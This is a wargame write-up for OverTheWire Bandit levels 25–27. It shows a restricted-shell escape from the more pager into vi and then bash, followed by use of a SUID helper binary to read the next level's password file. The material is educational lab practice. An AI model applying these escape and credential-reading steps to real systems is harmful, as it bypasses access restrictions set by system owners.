# Bandit Level 25 → Level 26

## Level Goal
The SSH private key for Bandit 26 is available in the Bandit 25 home directory. However, Bandit 26 uses a restricted shell instead of `/bin/bash`.

The objective is to identify the restricted shell and escape into a normal Bash shell.

## Commands Used
- `ls -la`
- `cat`
- `more`
- `vi`
- `id`
- `stty`
- `ssh`

## Step 1: Identify the Shell

Checked the user's shell configuration:

```bash
cat /etc/passwd | grep bandit26
```

The output showed:

```text
bandit26:x:11026:11026:bandit level 26:/home/bandit26:/usr/bin/showtext
```

The login shell was `/usr/bin/showtext`, not `/bin/bash`.

## Step 2: Inspect the Restricted Shell

Inspected the shell script:

```bash
cat /usr/bin/showtext
```

It executed:

```bash
exec more ~/text.txt
```

This explained why the `more` pager appeared immediately after login.

## Step 3: Prepare the Terminal

In the local Ubuntu terminal, reduced the terminal height:

```bash
stty rows 5 cols 80
```

Connected using the SSH private key:

```bash
ssh -tt -i ~/bandit26.key bandit26@bandit.labs.overthewire.org -p 2220
```

When `--More--` appeared, pressed `v` to open the `vi` editor.

## Step 4: Escape into Bash

Inside `vi`, pressed `Esc` and executed:

```vim
:set shell=/bin/bash
```

Then executed:

```vim
:shell
```

This opened a Bash shell.

Verified the current user:

```bash
id
```

The output confirmed `uid=11026(bandit26)`.

## Step 5: Discover the SUID Binary

Listed the home directory:

```bash
ls -la
```

Found:

```text
-rwsr-x--- 1 bandit27 bandit26 ... bandit27-do
```

Tested the binary:

```bash
./bandit27-do whoami
```

Output:

```text
bandit27
```

This confirmed that the program executed with the file owner's privileges.

## Step 6: Retrieve the Next Password

Executed:

```bash
./bandit27-do cat /etc/bandit_pass/bandit27
```

Successfully retrieved the password for Bandit 27.

## Key Concepts Learned

1. **Restricted Shell:** A shell configured to limit normal command-line access.
2. **Pager (`more`):** Displays text one screen at a time.
3. **Vi Editor:** A terminal-based text editor that supports command execution through its command mode.
4. **Shell Escape:** Using an application or editor to access a command shell.
5. **SUID (Set User ID):** Allows an executable to run with the privileges of its file owner.
6. **Linux File Permissions:** The `s` in `rwsr-x---` indicates the SUID permission on the owner execute bit.

## What I Learned

This level demonstrated how restricted shells can sometimes be escaped through interactive programs. It also introduced SUID binaries and how executable permissions affect privilege execution.
